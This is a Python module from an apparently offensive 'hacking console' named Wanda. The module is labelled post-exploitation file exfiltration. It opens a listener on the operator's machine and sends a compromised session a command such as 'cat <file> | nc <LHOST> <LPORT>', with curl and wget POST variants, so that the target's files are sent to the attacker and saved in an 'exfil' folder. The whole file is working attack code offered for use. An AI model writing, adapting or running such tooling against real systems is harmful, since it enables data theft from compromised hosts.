# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/post_file_download.py — NEW FILE. Pull files from session over HTTP.
import json
import os
import socket
import urllib.parse
import time
from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "post_file_download",
    "category": "session",
    "description": "File exfil — download files from session via HTTP",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "SESSION_ID": "",
    "REMOTE_PATH": "",
    "LPORT": "8888",
    "LHOST": "",          # your IP the session can call back to
    "TIMEOUT": "60",
}
REQUIRED = ["SESSION_ID", "REMOTE_PATH", "LHOST"]


def _find_session(sid):
    base = "workspaces"
    if not os.path.isdir(base):
        return None
    for ws in os.listdir(base):
        p = f"{base}/{ws}/sessions/{sid}.json"
        if os.path.isfile(p):
            with open(p) as f:
                return json.load(f)
    return None


def run(options, findings=None):
    sid = options["SESSION_ID"].strip()
    remote_path = options["REMOTE_PATH"].strip()
    lport = int(options.get("LPORT", "8888"))
    lhost = options["LHOST"].strip()
    timeout = int(options.get("TIMEOUT", "60"))

    module("POST-EXPLOIT FILE DOWNLOAD")
    info(f"Session: {sid}")
    info(f"Remote file: {remote_path}")
    info(f"Callback: http://{lhost}:{lport}/")

    session = _find_session(sid)
    if not session:
        err(f"session '{sid}' not found")
        return

    # start HTTP listener to receive file
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.settimeout(0.5)
    try:
        srv.bind(("0.0.0.0", lport))
        srv.listen(1)
    except Exception as e:
        err(f"cannot bind {lport}: {e}")
        return

    info("listener up — waiting for target to send file")
    divider()

    # send exfil command over SSH session
    target = session["target"]
    host, port = target.rsplit(":", 1)
    port = int(port)

    # command varies by target — try curl first, then wget, then nc
    # simpler: send the file over nc
    filename = os.path.basename(remote_path)
    commands = [
        f"cat {remote_path} | nc {lhost} {lport}",
        f"curl -X POST --data-binary @{remote_path} http://{lhost}:{lport}/",
        f"wget --post-file={remote_path} http://{lhost}:{lport}/ 2>/dev/null",
    ]

    # connect to session
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(10)
    try:
        s.connect((host, port))
    except Exception as e:
        err(f"cannot connect to session: {e}")
        srv.close()
        return

    # send first command
    try:
        s.sendall((commands[0] + "\n").encode())
        info(f"sent exfil command via session")
    except Exception as e:
        err(f"send failed: {e}")
        s.close()
        srv.close()
        return

    # accept connection with file
    info("waiting for file...")
    data_received = b""
    start = time.time()
    try:
        srv.settimeout(timeout)
        conn, addr = srv.accept()
        info(f"connection from {addr[0]}:{addr[1]}")
        conn.settimeout(timeout)
        while True:
            try:
                chunk = conn.recv(65536)
                if not chunk:
                    break
                data_received += chunk
                if len(data_received) > 10_000_000:  # 10MB cap
                    break
            except socket.timeout:
                break
        conn.close()
    except socket.timeout:
        warn(f"timeout waiting for file after {timeout}s")
    except Exception as e:
        warn(f"accept error: {e}")

    try:
        s.close()
    except Exception:
        pass
    srv.close()

    divider()
    if data_received:
        ws = findings.workspace if findings else "default"
        outdir = f"workspaces/{ws}/output/exfil"
        os.makedirs(outdir, exist_ok=True)
        out_path = f"{outdir}/{filename}"
        with open(out_path, "wb") as f:
            f.write(data_received)
        found(f"FILE DOWNLOADED: {len(data_received)} bytes")
        info(f"  saved: {out_path}")
        if findings:
            findings.add_vuln({
                "type": "file_exfil",
                "url": session["target"],
                "detail": f"downloaded {remote_path} — {len(data_received)} bytes",
            }, severity="HIGH")
        success("file download complete")
    else:
        info("no file data received")
        info("possible causes:")
        info("  - target cannot reach your LHOST (firewall/nat)")
        info("  - nc/curl/wget not installed on target")
        info("  - file unreadable by session user")
